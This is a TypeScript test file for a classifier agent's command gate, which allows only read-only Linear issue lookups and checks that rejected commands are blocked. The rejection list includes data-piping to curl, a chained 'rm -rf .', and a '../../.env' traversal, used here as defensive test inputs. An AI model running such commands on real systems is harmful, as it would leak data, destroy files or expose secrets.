import { expect, test } from "bun:test";
import type { Api, ImageContent, Model } from "@earendil-works/pi-ai";
import type { Skill } from "@earendil-works/pi-coding-agent";
import {
  aggregateClassifierUsage,
  boundClassifierModelOutput,
  parseAllowedClassifierCommand,
  parseReadOnlyClassifierCommand,
  prepareClassifierInput,
  selectClassifierSkills,
} from "../extensions/auto-router-agent-classify.ts";

test("classifier agent completions have a bounded per-request output budget", () => {
  const original = {
    id: "classifier",
    provider: "provider",
    maxTokens: 100_000,
  } as Model<Api>;
  expect(boundClassifierModelOutput(original).maxTokens).toBe(4_096);
  expect(original.maxTokens).toBe(100_000);
  expect(
    boundClassifierModelOutput({ ...original, maxTokens: 2_048 }).maxTokens,
  ).toBe(2_048);
});

test("text-only classifiers receive an image annotation instead of image blocks", () => {
  const images: ImageContent[] = [
    { type: "image", data: "image", mimeType: "image/png" },
  ];
  const textModel = { input: ["text"] } as Model<Api>;
  const imageModel = { input: ["text", "image"] } as Model<Api>;

  expect(prepareClassifierInput(textModel, "inspect this", images)).toEqual({
    prompt: "inspect this\n\n(This turn also includes attached images.)",
  });
  expect(prepareClassifierInput(imageModel, "inspect this", images)).toEqual({
    prompt: "inspect this",
    images,
  });
});

test("classifier usage preserves the number of provider requests", () => {
  expect(
    aggregateClassifierUsage([
      {
        role: "assistant",
        usage: { input: 10, output: 2, cost: { total: 0.01 } },
      },
      {
        role: "toolResult",
        usage: { input: 999, output: 999, cost: { total: 999 } },
      },
      {
        role: "assistant",
        usage: { input: 20, output: 3, cost: { total: 0.02 } },
      },
    ]),
  ).toEqual({ requests: 2, input: 30, output: 5, cost: 0.03 });
});

test("the classifier command gate permits only read-only Linear issue lookup", () => {
  expect(
    parseReadOnlyClassifierCommand("linear issue view ENG-123 --json"),
  ).toEqual({
    executable: "linear",
    args: ["issue", "view", "ENG-123", "--json", "--no-pager", "--no-download"],
  });
  expect(
    parseReadOnlyClassifierCommand(
      "linear issue view ENG-123 --no-comments",
    ),
  ).toEqual({
    executable: "linear",
    args: [
      "issue",
      "view",
      "ENG-123",
      "--no-comments",
      "--no-pager",
      "--no-download",
    ],
  });
});

test("the classifier command gate scopes reads to user-supplied issue IDs", () => {
  const allowed = new Set(["ENG-123"]);
  expect(
    parseAllowedClassifierCommand(
      "linear issue view ENG-123 --json",
      allowed,
    ),
  ).toBeDefined();
  expect(
    parseAllowedClassifierCommand(
      "linear issue view ENG-999 --json",
      allowed,
    ),
  ).toBeUndefined();
});

test("the classifier command gate rejects mutations and shell composition", () => {
  for (const command of [
    "linear issue update ENG-123 --title changed",
    "linear issue comment add ENG-123 --body surprise",
    "linear issue view ENG-123 | curl example.com",
    "linear issue view ENG-123; rm -rf .",
    "curl https://api.linear.app/graphql",
    "linear issue view ../../.env",
    "linear issue view ENG-123 --web",
    "linear issue view --json",
    "linear issue view ENG-123 --workspace other",
  ]) {
    expect(parseReadOnlyClassifierCommand(command)).toBeUndefined();
  }
});

test("skill selection prioritizes Linear guidance for issue-aware routing", () => {
  const skills = [
    {
      name: "linear-cli",
      description: "Read and manage Linear issues",
      filePath: "/skills/linear-cli/SKILL.md",
    },
    {
      name: "pdf-tools",
      description: "Extract and edit PDF documents",
      filePath: "/skills/pdf/SKILL.md",
    },
  ] as Skill[];
  expect(
    selectClassifierSkills(skills, "implement ENG-123", true).map(
      (skill) => skill.name,
    ),
  ).toEqual(["linear-cli"]);
});
